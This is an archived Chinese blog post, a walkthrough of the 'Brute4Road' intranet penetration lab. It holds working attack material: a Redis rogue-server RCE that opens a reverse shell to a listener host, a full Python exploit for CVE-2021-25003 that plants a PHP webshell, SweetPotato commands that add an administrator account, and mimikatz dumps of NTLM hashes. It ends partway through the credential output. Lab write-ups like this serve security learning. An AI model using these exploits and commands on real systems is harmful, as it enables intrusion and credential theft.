---
title: 春秋云境-Brute4Road
author: sunempty
blog_name: sunempty
blog_url: https://sun1028.top/
source_url: https://sun1028.top/2026/02/17/%E6%98%A5%E7%A7%8B%E4%BA%91%E5%A2%83-brute4road
published_at: '2026-02-17'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Web
- Java
- CTF
- 学习笔记
- sunempty
- 云境
- 内网渗透
summary: 考点： redis主从复制rce base64命令提权 sweetpotato提权 约束性委派 ┌────── […]
license: 版权归原作者所有
content_hash: sha256:f64eebb3d8e18fd144c011f3077f3e0917ea74c67c1b636902997503fd1261dc
---

> **原文标题**：春秋云境-Brute4Road
> **作者 / 博客**：sunempty（[sunempty](https://sun1028.top/)）
> **原文链接**：<https://sun1028.top/2026/02/17/%E6%98%A5%E7%A7%8B%E4%BA%91%E5%A2%83-brute4road>
> **发布日期**：2026-02-17 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

考点：

- redis主从复制rce
- base64命令提权
- sweetpotato提权
- 约束性委派

```
┌──────────────────────────────────────────────┐
│    ___                              _        │
│   / _ \     ___  ___ _ __ __ _  ___| | __    │
│  / /_\/____/ __|/ __| '__/ _` |/ __| |/ /    │
│ / /_\\_____\__ \ (__| | | (_| | (__|   <     │
│ \____/     |___/\___|_|  \__,_|\___|_|\_\    │
└──────────────────────────────────────────────┘
      Fscan Version: 2.0.0
​
[2026-02-12 13:03:14] [INFO] 暴力破解线程数: 1
[2026-02-12 13:03:14] [INFO] 开始信息扫描
[2026-02-12 13:03:14] [INFO] 最终有效主机数量: 1
[2026-02-12 13:03:14] [INFO] 开始主机扫描
[2026-02-12 13:03:14] [INFO] 有效端口数量: 233
[2026-02-12 13:03:14] [SUCCESS] 端口开放 39.98.116.19:80
[2026-02-12 13:03:14] [SUCCESS] 端口开放 39.98.116.19:22
[2026-02-12 13:03:14] [SUCCESS] 端口开放 39.98.116.19:6379
[2026-02-12 13:03:14] [SUCCESS] 端口开放 39.98.116.19:21
[2026-02-12 13:03:14] [SUCCESS] 服务识别 39.98.116.19:22 => [ssh] 版本:7.4 产品:OpenSSH 信息:protocol 2.0 Banner:[SSH-2.0-OpenSSH_7.4.]
[2026-02-12 13:03:14] [SUCCESS] 服务识别 39.98.116.19:21 => [ftp] 版本:3.0.2 产品:vsftpd 系统:Unix Banner:[220 (vsFTPd 3.0.2).]
[2026-02-12 13:03:19] [SUCCESS] 服务识别 39.98.116.19:80 => [http] 版本:1.20.1 产品:nginx
[2026-02-12 13:03:19] [SUCCESS] 服务识别 39.98.116.19:6379 => [redis] 版本:5.0.12 产品:Redis key-value store
[2026-02-12 13:03:23] [INFO] 存活端口数量: 4
[2026-02-12 13:03:23] [INFO] 开始漏洞扫描
[2026-02-12 13:03:23] [INFO] 加载的插件: ftp, redis, ssh, webpoc, webtitle
[2026-02-12 13:03:23] [SUCCESS] 网站标题 http://39.98.116.19       状态码:200 长度:4833   标题:Welcome to CentOS
[2026-02-12 13:03:24] [SUCCESS] 匿名登录成功!
[2026-02-12 13:03:26] [SUCCESS] Redis 39.98.116.19:6379 发现未授权访问 文件位置:/usr/local/redis/db/dump.rdb
[2026-02-12 13:03:30] [SUCCESS] Redis无密码连接成功: 39.98.116.19:6379
[2026-02-12 13:03:30] [SUCCESS] 扫描已完成: 5/5
```

可以看到有redis未授权访问，还有ftp匿名登陆，登上去没什么东西就不放了

```
redis-cli.exe -h 39.98.116.19
39.98.116.19:6379> info
# Server
redis_version:5.0.12
redis_git_sha1:00000000
redis_git_dirty:0
redis_build_id:2ad8bcf68fa4977
redis_mode:standalone
os:Linux 3.10.0-1160.62.1.el7.x86_64 x86_64
arch_bits:64
multiplexing_api:epoll
atomicvar_api:atomic-builtin
gcc_version:4.8.5
process_id:888
run_id:5a7c7c6e972a1a4471635ad27fb3a591f74e6eca
tcp_port:6379
uptime_in_seconds:199
uptime_in_days:0
hz:10
configured_hz:10
lru_clock:9265028
executable:/usr/local/bin/redis-server
config_file:/usr/local/redis/redis.conf
```

查看版本为`5.0.12`可以打redis主从复制RCE

[主从复制脚本](https://github.com/n0b0dyCN/redis-rogue-server)

```
[root@iZ2ze7q88ef5hrmxc09xntZ redis-rogue-server-master]# python3 redis-rogue-server.py --rhost 39.98.116.19 --lhost 39.107.115.191 --lport 21002
______         _ _      ______                         _____
| ___ \       | (_)     | ___ \                       /  ___|
| |_/ /___  __| |_ ___  | |_/ /___   __ _ _   _  ___  \ `--.  ___ _ ____   _____ _ __
|    // _ \/ _` | / __| |    // _ \ / _` | | | |/ _ \  `--. \/ _ \ '__\ \ / / _ \ '__|
| |\ \  __/ (_| | \__ \ | |\ \ (_) | (_| | |_| |  __/ /\__/ /  __/ |   \ V /  __/ |
\_| \_\___|\__,_|_|___/ \_| \_\___/ \__, |\__,_|\___| \____/ \___|_|    \_/ \___|_|
                                     __/ |
                                    |___/
@copyright n0b0dy @ r3kapig

[info] TARGET 39.98.116.19:6379
[info] SERVER 39.107.115.191:21002
[info] Setting master...
[info] Setting dbfilename...
[info] Loading module...
[info] Temerory cleaning up...
What do u want, [i]nteractive shell or [r]everse shell: r
[info] Open reverse shell...
Reverse server address: 39.107.115.191
Reverse server port: 2333
[info] Reverse shell payload sent.
[info] Check at 39.107.115.191:2333
[info] Unload module...
```

交互式方便一些`python -c 'import pty; pty.spawn("/bin/bash")'`

![](./images/02.webp)

```
[redis@centos-web01 db]$ id
id
uid=1000(redis) gid=1000(redis) groups=1000(redis)
权限很低
```

看了sudo要密码看不了，查找suid

```
[redis@centos-web01 db]$ find / -perm -u=s -type f 2>/dev/null
find / -perm -u=s -type f 2>/dev/null
/usr/sbin/pam_timestamp_check
/usr/sbin/usernetctl
/usr/sbin/unix_chkpwd
/usr/bin/at
/usr/bin/chfn
/usr/bin/gpasswd
/usr/bin/passwd
/usr/bin/chage
/usr/bin/base64
/usr/bin/umount
/usr/bin/su
/usr/bin/chsh
/usr/bin/sudo
/usr/bin/crontab
/usr/bin/newgrp
/usr/bin/mount
/usr/bin/pkexec
/usr/libexec/dbus-1/dbus-daemon-launch-helper
/usr/lib/polkit-1/polkit-agent-helper-1
```

使用base64读文件

![](./images/03.webp)

```
[redis@centos-web01 db]$ base64 "/home/redis/flag/flag01" | base64 -d
base64 "/home/redis/flag/flag01" | base64 -d
 ██████                    ██              ██  ███████                           ██
░█░░░░██                  ░██             █░█ ░██░░░░██                         ░██
░█   ░██  ██████ ██   ██ ██████  █████   █ ░█ ░██   ░██   ██████   ██████       ░██
░██████  ░░██░░█░██  ░██░░░██░  ██░░░██ ██████░███████   ██░░░░██ ░░░░░░██   ██████
░█░░░░ ██ ░██ ░ ░██  ░██  ░██  ░███████░░░░░█ ░██░░░██  ░██   ░██  ███████  ██░░░██
░█    ░██ ░██   ░██  ░██  ░██  ░██░░░░     ░█ ░██  ░░██ ░██   ░██ ██░░░░██ ░██  ░██
░███████ ░███   ░░██████  ░░██ ░░██████    ░█ ░██   ░░██░░██████ ░░████████░░██████
░░░░░░░  ░░░     ░░░░░░    ░░   ░░░░░░     ░  ░░     ░░  ░░░░░░   ░░░░░░░░  ░░░░░░

flag01: flag{76bed46c-7544-49d4-a878-767e6bfa8ea7}

Congratulations! ! !
Guess where is the second flag?
```

上传fscan和代理工具打内网

```
[redis@centos-web01 tmp]$ ipconfig
ipconfig
bash: ipconfig: command not found
[redis@centos-web01 tmp]$ chmod +x *
chmod +x *
[redis@centos-web01 tmp]$ hostname -i
hostname -i
172.22.2.7
```

这里用ifconfig发现看不到，改用hostname

```
./fscan -h 172.22.2.7/24

   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.4
start infoscan
trying RunIcmp2
The current user permissions unable to send icmp packets
start ping
(icmp) Target 172.22.2.34     is alive
(icmp) Target 172.22.2.7      is alive
(icmp) Target 172.22.2.3      is alive
(icmp) Target 172.22.2.18     is alive
(icmp) Target 172.22.2.16     is alive
[*] Icmp alive hosts len is: 5
172.22.2.7:80 open
172.22.2.7:22 open
172.22.2.7:21 open
172.22.2.3:88 open
172.22.2.34:139 open
172.22.2.16:135 open
172.22.2.34:135 open
172.22.2.3:135 open
172.22.2.16:80 open
172.22.2.18:80 open
172.22.2.18:22 open
172.22.2.7:6379 open
172.22.2.16:1433 open
172.22.2.16:445 open
172.22.2.18:445 open
172.22.2.3:445 open
172.22.2.34:445 open
172.22.2.16:139 open
172.22.2.18:139 open
172.22.2.3:139 open
[*] alive ports len is: 20
start vulscan
[*] NetInfo
[*]172.22.2.3
   [->]DC
   [->]172.22.2.3
[*] NetInfo
[*]172.22.2.16
   [->]MSSQLSERVER
   [->]172.22.2.16
[*] WebTitle http://172.22.2.7         code:200 len:4833   title:Welcome to CentOS
[*] NetInfo
[*]172.22.2.34
   [->]CLIENT01
   [->]172.22.2.34
[*] NetBios 172.22.2.34     XIAORANG\CLIENT01
[*] OsInfo 172.22.2.16  (Windows Server 2016 Datacenter 14393)
[*] WebTitle http://172.22.2.16        code:404 len:315    title:Not Found
[*] NetBios 172.22.2.3      [+] DC:DC.xiaorang.lab               Windows Server 2016 Datacenter 14393
[*] NetBios 172.22.2.18     WORKGROUP\UBUNTU-WEB02
[*] OsInfo 172.22.2.3   (Windows Server 2016 Datacenter 14393)
[*] NetBios 172.22.2.16     MSSQLSERVER.xiaorang.lab            Windows Server 2016 Datacenter 14393
[+] ftp 172.22.2.7:21:anonymous
   [->]pub
[*] WebTitle http://172.22.2.18        code:200 len:57738  title:又一个WordPress站点
已完成 20/20
[*] 扫描结束,耗时: 15.83239473s
```

- 172.22.2.7 当前机器
- 172.22.2.34 XIAORANG\CLIENT01
- 172.22.2.3 DC:DC.xiaorang.lab
- 172.22.2.16 MSSQLSERVER.xiaorang.lab
- 172.22.2.18 WORKGROUP\UBUNTU-WEB02

![](./images/04.webp)

WordPress站点，可以用wpscan扫一下

```
proxychains4 wpscan --url http://172.22.2.18/
```

![](./images/05.webp)

WPCargo插件存在[CVE-2021-25003](https://github.com/biulove0x/CVE-2021-25003)，我这里直接用的网上找到的脚本，全局代理弄好可以直接本地运行

```
import sys
import binascii
import requests

# This is a magic string that when treated as pixels and compressed using the png
# algorithm, will cause <?=$_GET[1]($_POST[2]);?> to be written to the png file
payload = '2f49cf97546f2c24152b216712546f112e29152b1967226b6f5f50'

def encode_character_code(c: int):
    return '{:08b}'.format(c).replace('0', 'x')

text = ''.join([encode_character_code(c) for c in binascii.unhexlify(payload)])[1:]

destination_url = 'http://172.22.2.18/'
cmd = 'ls'

# With 1/11 scale, '1's will be encoded as single white pixels, 'x's as single black pixels.
requests.get(
    f"{destination_url}wp-content/plugins/wpcargo/includes/barcode.php?text={text}&sizefactor=.090909090909&size=1&filepath=/var/www/html/webshell.php"
)

# We have uploaded a webshell - now let's use it to execute a command.
print(requests.post(
    f"{destination_url}webshell.php?1=system", data={"2": cmd}
).content.decode('ascii', 'ignore'))
```

![](./images/06.webp)

直接就可以蚁剑连接

![](./images/07.webp)

翻了半天文件没找到flag，虚拟终端也没法用，最后在`wp-config.php`文件中看到数据库账号密码，尝试连接

![](./images/08.webp)

```
wpuser
WpuserEha8Fgj9
```

![](./images/09.webp)

得到flag02

![](./images/10.webp)

在S0meth1ng_y0u_m1ght_1ntereSted中有一个密码表，猜测是可以爆破用户密码

```
F:\渗透工具\ONE-FOX集成工具箱-V8.2\gui_scan\fscan>.\fscan.exe -h 172.22.2.16 -m mssql -pwdf C:\Users\ASUS\Desktop\172.22.2.18_20260212140746.txt

   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.3
-m  mssql  start scan the port: 1433
start infoscan
172.22.2.16:1433 open
[*] alive ports len is: 1
start vulscan
[+] mssql:172.22.2.16:1433:sa ElGNkOiC
```

MDUT连接一下

![](./images/11.webp)

成功加载

![](./images/12.webp)

需要提权，利用土豆家族，上传甜土豆提权

![](./images/13.webp)

添加用户

```
C:/Users/Public/SweetPotato.exe -a "net user sunsun qwer1234! /add"
C:/Users/Public/SweetPotato.exe -a "net localgroup administrators sunsun /add"
```

然后我们rdp远程连接上去

![](./images/14.webp)

找到经典目录下的flag

然后进行域信息收集

```
C:\Users\sunsun>systeminfo

主机名:           MSSQLSERVER
OS 名称:          Microsoft Windows Server 2016 Datacenter
OS 版本:          10.0.14393 暂缺 Build 14393
OS 制造商:        Microsoft Corporation
OS 配置:          成员服务器
OS 构件类型:      Multiprocessor Free
注册的所有人:
注册的组织:       Aliyun
产品 ID:          00376-40000-00000-AA947
初始安装日期:     2022/6/8, 16:30:01
系统启动时间:     2026/2/12, 13:31:09
系统制造商:       Alibaba Cloud
系统型号:         Alibaba Cloud ECS
系统类型:         x64-based PC
处理器:           安装了 1 个处理器。
                  [01]: Intel64 Family 6 Model 85 Stepping 7 GenuineIntel ~2500 Mhz
BIOS 版本:        SeaBIOS 449e491, 2014/4/1
Windows 目录:     C:\Windows
系统目录:         C:\Windows\system32
启动设备:         \Device\HarddiskVolume1
系统区域设置:     zh-cn;中文(中国)
输入法区域设置:   zh-cn;中文(中国)
时区:             (UTC+08:00) 北京，重庆，香港特别行政区，乌鲁木齐
物理内存总量:     3,950 MB
可用的物理内存:   1,327 MB
虚拟内存: 最大值: 4,654 MB
虚拟内存: 可用:   882 MB
虚拟内存: 使用中: 3,772 MB
页面文件位置:     C:\pagefile.sys
域:               xiaorang.lab
登录服务器:       \\MSSQLSERVER
修补程序:         安装了 6 个修补程序。
                  [01]: KB5013625
                  [02]: KB4049065
                  [03]: KB4486129
                  [04]: KB4486131
                  [05]: KB5014026
                  [06]: KB5013952
网卡:             安装了 1 个 NIC。
                  [01]: Red Hat VirtIO Ethernet Adapter
                      连接名:      以太网
                      启用 DHCP:   是
                      DHCP 服务器: 172.22.255.253
                      IP 地址
                        [01]: 172.22.2.16
                        [02]: fe80::1c85:20ab:6ee8:ed1c
Hyper-V 要求:     已检测到虚拟机监控程序。将不显示 Hyper-V 所需的功能。

C:\Users\sunsun>net view /domain
发生系统错误 6118。

此工作组的服务器列表当前无法使用
```

![](./images/15.webp)

![](./images/16.webp)

MSSQLSERVER 配置了到 DC LDAP 和 CIFS 服务的约束性委派

传个猕猴桃mimikatz.exe上去并用管理员身份运行

```
提升权限 命令：privilege::debug
提取登录凭据 命令 sekurlsa::logonpasswords
```

```
  .#####.   mimikatz 2.2.0 (x64) #18362 Feb 29 2020 11:13:36
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \ / ##       > http://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
  '#####'        > http://pingcastle.com / http://mysmartlogon.com   ***/

mimikatz # privilege:debug
ERROR mimikatz_doLocal ; "privilege:debug" command of "standard" module not found !

Module :        standard
Full name :     Standard module
Description :   Basic commands (does not require module name)

            exit  -  Quit mimikatz
             cls  -  Clear screen (doesn't work with redirections, like PsExec)
          answer  -  Answer to the Ultimate Question of Life, the Universe, and Everything
          coffee  -  Please, make me a coffee!
           sleep  -  Sleep an amount of milliseconds
             log  -  Log mimikatz input/output to file
          base64  -  Switch file input/output base64
         version  -  Display some version informations
              cd  -  Change or display current directory
       localtime  -  Displays system local date and time (OJ command)
        hostname  -  Displays system local hostname

mimikatz # privilege::debug
Privilege '20' OK

mimikatz # sekurlsa::logonpasswords

Authentication Id : 0 ; 12322417 (00000000:00bc0671)
Session           : RemoteInteractive from 2
User Name         : sunsun
Domain            : MSSQLSERVER
Logon Server      : MSSQLSERVER
Logon Time        : 2026/2/12 14:31:05
SID               : S-1-5-21-1403470932-1755135066-2609122076-1027
        msv :
         [00000003] Primary
         * Username : sunsun
         * Domain   : MSSQLSERVER
         * NTLM     : 6912928308e3cda903e6d75bd6091a20
         * SHA1     : 4687d6f9b23b55f21825bc5157fe2cbe707c07de
        tspkg :
        wdigest :
         * Username : sunsun
         * Domain   : MSSQLSERVER
         * Password : (null)
        kerberos :
         * Username : sunsun
         * Domain   : MSSQLSERVER
         * Password : (null)
        ssp :
        credman :

Authentication Id : 0 ; 12322381 (00000000:00bc064d)
Session           : RemoteInteractive from 2
User Name         : sunsun
Domain            : MSSQLSERVER
Logon Server      : MSSQLSERVER
Logon Time        : 2026/2/12 14:31:05
SID               : S-1-5-21-1403470932-1755135066-2609122076-1027
        msv :
         [00000003] Primary
         * Username : sunsun
         * Domain   : MSSQLSERVER
         * NTLM     : 6912928308e3cda903e6d75bd6091a20
         * SHA1     : 4687d6f9b23b55f21825bc5157fe2cbe707c07de
        tspkg :
        wdigest :
         * Username : sunsun
         * Domain   : MSSQLSERVER
         * Password : (null)
        kerberos :
         * Username : sunsun
         * Domain   : MSSQLSERVER
         * Password : (null)
        ssp :
        credman :

Authentication Id : 0 ; 12288516 (00000000:00bb8204)
Session           : Interactive from 2
User Name         : DWM-2
Domain            : Window Manager
Logon Server      : (null)
Logon Time        : 2026/2/12 14:31:04
SID               : S-1-5-90-0-2
        msv :
         [00000003] Primary
         * Username : MSSQLSERVER$
         * Domain   : XIAORANG
         * NTLM     : f7a58520605b44db4c5f68a5ed9ebd03
         * SHA1     : 62f04887d8bccb8533ad69aeec560f8058ad317f
        tspkg :
        wdigest :
         * Username : MSSQLSERVER$
         * Domain   : XIAORANG
         * Password : (null)
        kerberos :
         * Username : MSSQLSERVER$
         * Domain   : xiaorang.lab
         * Password : 95 64 2a 1e 0b 4d 94 8b cc 06 d5 65 8a 2e ae 70 9b 5a fc 92 e4 77 7b c8 1c e9 aa 5a b9 8a 17 c2 22 46 29 86 fe f4 e3 91 aa 0a 13 0d e3 ae 05 0e 50 c5 ad 41 ea 0b ba 7a f8 83 88 86 c1 ab 77 70 36 cb ac 5a 7e 42 14 66 2b 0a 08 72 36 7e 8e 8e 86 bb f7 53 ad a3 17 ac 97 df ce f4 36 2a fc ab ea 76 fd 89 c1 03 42 2d a2 15 30 bc 38 ca 89 44 6b 65 1f b5 bc b9 4a 45 88 17 46 49 fd a6 78 d3 70 19 7f 15 f0 bb 26 35 44 29 6d 01 5e 70 50 9e f2 c7 5c a7 73 53 c7 b8 64 ea b1 b1 86 0e fe 27 f2 f2 42 3b c0 82 b5 52 e6 ae 20 a7 ed 21 67 8b db 58 66 83 6d 92 2b a8 e9 2c 7a 83 c0 fc 8b 34 3c 0f 65 8e 27 e4 ce bb 96 4a a7 2b 0e e6 03 53 16 0d 6f 3b 9f 0f 9c b0 53 47 63 24 19 4f fd 96 35 b0 b3 9c f2 9f 5d 60 07 7d ed e9 fb 63 5e b4
        ssp :
        credman :

Authentication Id : 0 ; 217324 (00000000:000350ec)
Session           : Interactive from 0
User Name         : MSSQLSERVER19
Domain            : MSSQLSERVER
Logon Server      : MSSQLSERVER
Logon Time        : 2026/2/12 13:31:46
SID               : S-1-5-21-1403470932-1755135066-2609122076-1022
        msv :
         [00000003] Primary
         * Username : MSSQLSERVER19
         * Domain   : MSSQLSERVER
         * NTLM     : 9ce3bb5769303e1258f792792310e33b
         * SHA1     : 1a2452c461d89c45f199454f59771f17423e72f9
        tspkg :
        wdigest :
         * Username : MSSQLSERVER19
         * Domain   : MSSQLSERVER
         * Password : (null)
        kerberos :
         * Username : MSSQLSERVER19
         * Domain   : MSSQLSERVER
         * Password : (null)
        ssp :
        credman :

Authentication Id : 0 ; 217242 (00000000:0003509a)
Session           : Interactive from 0
User Name         : MSSQLSERVER18
Domain            : MSSQLSERVER
Logon Server      : MSSQLSERVER
Logon Time        : 2026/2/12 13:31:46
SID               : S-1-5-21-1403470932-1755135066-2609122076-1021
        msv :
         [00000003] Primary
         * Username : MSSQLSERVER18
         * Domain   : MSSQLSERVER
         * NTLM     : 31de1b5e8995c7f91070f4a409599c50
         * SHA1     : 070c0d12760e50812236b5717c75222a206aace8
        tspkg :
        wdigest :
         * Username : MSSQLSERVER18
         * Domain   : MSSQLSERVER
         * Password : (null)
        kerberos :
         * Username : MSSQLSERVER18
         * Domain   : MSSQLSERVER
         * Password : (null)
        ssp :
        credman :

Authentication Id : 0 ; 217079 (00000000:00034ff7)
Session           : Interactive from 0
User Name         : MSSQLSERVER16
Domain            : MSSQLSERVER
Logon Server      : MSSQLSERVER
Logon Time        : 2026/2/12 13:31:46
SID               : S-1-5-21-1403470932-1755135066-2609122076-1019
        msv :
         [00000003] Primary
         * Username : MSSQLSERVER16
         * Domain   : MSSQLSERVER
         * NTLM     : 42c0eed1872923f6b60118d9711282a6
         * SHA1     : dcf14b63c01e9d5a9d4d9c25d1b2eb6c65c2e3a6
        tspkg :
        wdigest :
         * Username : MSSQLSERVER16
         * Domain   : MSSQLSERVER
         * Password : (null)
        kerberos :
         * Username : MSSQLSERVER16
         * Domain   : MSSQLSERVER
         * Password : (null)
        ssp :
        credman :

Authentication Id : 0 ; 216997 (00000000:00034fa5)
Session           : Interactive from 0
User Name         : MSSQLSERVER15
Domain            : MSSQLSERVER
Logon Server      : MSSQLSERVER
Logon Time        : 2026/2/12 13:31:46
SID               : S-1-5-21-1403470932-1755135066-2609122076-1018
        msv :
         [00000003] Primary
         * Username : MSSQLSERVER15
         * Domain   : MSSQLSERVER
         * NTLM     : 6eeb34930fa71d82a464ce235261effd
         * SHA1     : 1dfc6d66d9cfdbaa5fc091fedde9a3387771d09b
        tspkg :
        wdigest :
         * Username : MSSQLSERVER15
         * Domain   : MSSQLSERVER
         * Password : (null)
        kerberos :
         * Username : MSSQLSERVER15
         * Domain   : MSSQLSERVER
         * Password : (null)
        ssp :
        credman :

Authentication Id : 0 ; 216835 (00000000:00034f03)
Session           : Interactive from 0
User Name         : MSSQLSERVER13
Domain            : MSSQLSERVER
Logon Server      : MSSQLSERVER
Logon Time        : 2026/2/12 13:31:46
SID               : S-1-5-21-1403470932-1755135066-2609122076-1016
        msv :
         [00000003] Primary
         * Username : MSSQLSERVER13
         * Domain   : MSSQLSERVER
         * NTLM     : b808e9a53247721e84cc314c870080c5
         * SHA1     : 47a42f4a6eed2b2d90f342416f42e2696052f546
        tspkg :
        wdigest :
         * Username : MSSQLSERVER13
         * Domain   : MSSQLSERVER
         * Password : (null)
        kerberos :
         * Username : MSSQLSERVER13
         * Domain   : MSSQLSERVER
         * Password : (null)
        ssp :
        credman :

Authentication Id : 0 ; 216588 (00000000:00034e0c)
Session           : Interactive from 0
User Name         : MSSQLSERVER10
Domain            : MSSQLSERVER
Logon Server      : MSSQLSERVER
Logon Time        : 2026/2/12 13:31:46
SID               : S-1-5-21-1403470932-1755135066-2609122076-1013
        msv :
         [00000003] Primary
         * Username : MSSQLSERVER10
         * Domain   : MSSQLSERVER
         * NTLM     : c3e7aa593081ae1b210547da7d46819b
         * SHA1     : 3bf20cfece021438cf86617f5cabc5e7a69038f7
        tspkg :
        wdigest :
         * Username : MSSQLSERVER10
         * Domain   : MSSQLSERVER
         * Password : (null)
        kerberos :
         * Username : MSSQLSERVER10
         * Domain   : MSSQLSERVER
         * Password : (null)
        ssp :
        credman :

Authentication Id : 0 ; 216341 (00000000:00034d15)
Session           : Interactive from 0
User Name         : MSSQLSERVER07
Domain            : MSSQLSERVER
Logon Server      : MSSQLSERVER
Logon Time        : 2026/2/12 13:31:46
SID               : S-1-5-21-1403470932-1755135066-2609122076-1010
        msv :
         [00000003] Primary
         * Username : MSSQLSERVER07
         * Domain   : MSSQLSERVER
         * NTLM     : f9f990df1bc869cc205d2513b788a5b8
         * SHA1     : 79746cfe5a2f1eec4350a6b64d87b01455ef9030
        tspkg :
        wdigest :
         * Username : MSSQLSERVER07
         * Domain   : MSSQLSERVER
         * Password : (null)
        kerberos :
         * Username : MSSQLSERVER07
         * Domain   : MSSQLSERVER
         * Password : (null)
        ssp :
        credman :

Authentication Id : 0 ; 216088 (00000000:00034c18)
Session           : Interactive from 0
User Name         : MSSQLSERVER04
Domain            : MSSQLSERVER
Logon Server      : MSSQLSERVER
Logon Time        : 2026/2/12 13:31:46
SID               : S-1-5-21-1403470932-1755135066-2609122076-1007
        msv :
         [00000003] Primary
         * Username : MSSQLSERVER04
         * Domain   : MSSQLSERVER
         * NTLM     : 36bd3cceea3d413e8111b0bef32da84d
         * SHA1     : 414d2c783a3fb2ba855e41c243c583bb0604fe02
        tspkg :
        wdigest :
         * Username : MSSQLSERVER04
         * Domain   : MSSQLSERVER
         * Password : (null)
        kerberos :
         * Username : MSSQLSERVER04
         * Domain   : MSSQLSERVER
         * Password : (null)
        ssp :
        credman :

Authentication Id : 0 ; 95928 (00000000:000176b8)
Session           : Service from 0
User Name         : SSISTELEMETRY130
Domain            : NT Service
Logon Server      : (null)
Logon Time        : 2026/2/12 13:31:31
SID               : S-1-5-80-1625532266-625503396-2441596095-4129757946-3375356652
        msv :
         [00000003] Primary
         * Username : MSSQLSERVER$
         * Domain   : XIAORANG
         * NTLM     : f7a58520605b44db4c5f68a5ed9ebd03
         * SHA1     : 62f04887d8bccb8533ad69aeec560f8058ad317f
        tspkg :
        wdigest :
         * Username : MSSQLSERVER$
         * Domain   : XIAORANG
         * Password : (null)
        kerberos :
         * Username : MSSQLSERVER$
         * Domain   : xiaorang.lab
         * Password : 95 64 2a 1e 0b 4d 94 8b cc 06 d5 65 8a 2e ae 70 9b 5a fc 92 e4 77 7b c8 1c e9 aa 5a b9 8a 17 c2 22 46 29 86 fe f4 e3 91 aa 0a 13 0d e3 ae 05 0e 50 c5 ad 41 ea 0b ba 7a f8 83 88 86 c1 ab 77 70 36 cb ac 5a 7e 42 14 66 2b 0a 08 72 36 7e 8e 8e 86 bb f7 53 ad a3 17 ac 97 df ce f4 36 2a fc ab ea 76 fd 89 c1 03 42 2d a2 15 30 bc 38 ca 89 44 6b 65 1f b5 bc b9 4a 45 88 17 46 49 fd a6 78 d3 70 19 7f 15 f0 bb 26 35 44 29 6d 01 5e 70 50 9e f2 c7 5c a7 73 53 c7 b8 64 ea b1 b1 86 0e fe 27 f2 f2 42 3b c0 82 b5 52 e6 ae 20 a7 ed 21 67 8b db 58 66 83 6d 92 2b a8 e9 2c 7a 83 c0 fc 8b 34 3c 0f 65 8e 27 e4 ce bb 96 4a a7 2b 0e e6 03 53 16 0d 6f 3b 9f 0f 9c b0 53 47 63 24 19 4f fd 96 35 b0 b3 9c f2 9f 5d 60 07 7d ed e9 fb 63 5e b4
        ssp :
        credman :

Authentication Id : 0 ; 94051 (00000000:00016f63)
Session           : Service from 0
User Name         : MsDtsServer130
Domain            : NT Service
Logon Server      : (null)
Logon Time        : 2026/2/12 13:31:30
SID               : S-1-5-80-3763098489-2620711134-3767674660-4164406483-1621732
        msv :
         [00000003] Primary
         * Username : MSSQLSERVER$
         * Domain   : XIAORANG
         * NTLM     : f7a58520605b44db4c5f68a5ed9ebd03
         * SHA1     : 62f04887d8bccb8533ad69aeec560f8058ad317f
        tspkg :
        wdigest :
         * Username : MSSQLSERVER$
         * Domain   : XIAORANG
         * Password : (null)
        kerberos :
         * Username : MSSQLSERVER$
         * Domain   : xiaorang.lab
         * Password : 95 64 2a 1e 0b 4d 94 8b cc 06 d5 65 8a 2e ae 70 9b 5a fc 92 e4 77 7b c8 1c e9 aa 5a b9 8a 17 c2 22 46 29 86 fe f4 e3 91 aa 0a 13 0d e3 ae 05 0e 50 c5 ad 41 ea 0b ba 7a f8 83 88 86 c1 ab 77 70 36 cb ac 5a 7e 42 14 66 2b 0a 08 72 36 7e 8e 8e 86 bb f7 53 ad a3 17 ac 97 df ce f4 36 2a fc ab ea 76 fd 89 c1 03 42 2d a2 15 30 bc 38 ca 89 44 6b 65 1f b5 bc b9 4a 45 88 17 46 49 fd a6 78 d3 70 19 7f 15 f0 bb 26 35 44 29 6d 01 5e 70 50 9e f2 c7 5c a7 73 53 c7 b8 64 ea b1 b1 86 0e fe 27 f2 f2 42 3b c0 82 b5 52 e6 ae 20 a7 ed 21 67 8b db 58 66 83 6d 92 2b a8 e9 2c 7a 83 c0 fc 8b 34 3c 0f 65 8e 27 e4 ce bb 96 4a a7 2b 0e e6 03 53 16 0d 6f 3b 9f 0f 9c b0 53 47 63 24 19 4f fd 96 35 b0 b3 9c f2 9f 5d 60 07 7d ed e9 fb 63 5e b4
        ssp :
        credman :

Authentication Id : 0 ; 94005 (00000000:00016f35)
Session           : Service from 0
User Name         : ReportServer
Domain            : NT Service
Logon Server      : (null)
Logon Time        : 2026/2/12 13:31:30
SID               : S-1-5-80-2885764129-887777008-271615777-1616004480-2722851051
        msv :
         [00000003] Primary
         * Username : MSSQLSERVER$
         * Domain   : XIAORANG
         * NTLM     : f7a58520605b44db4c5f68a5ed9ebd03
         * SHA1     : 62f04887d8bccb8533ad69aeec560f8058ad317f
        tspkg :
        wdigest :
         * Username : MSSQLSERVER$
         * Domain   : XIAORANG
         * Password : (null)
        kerberos :
         * Username : MSSQLSERVER$
         * Domain   : xiaorang.lab
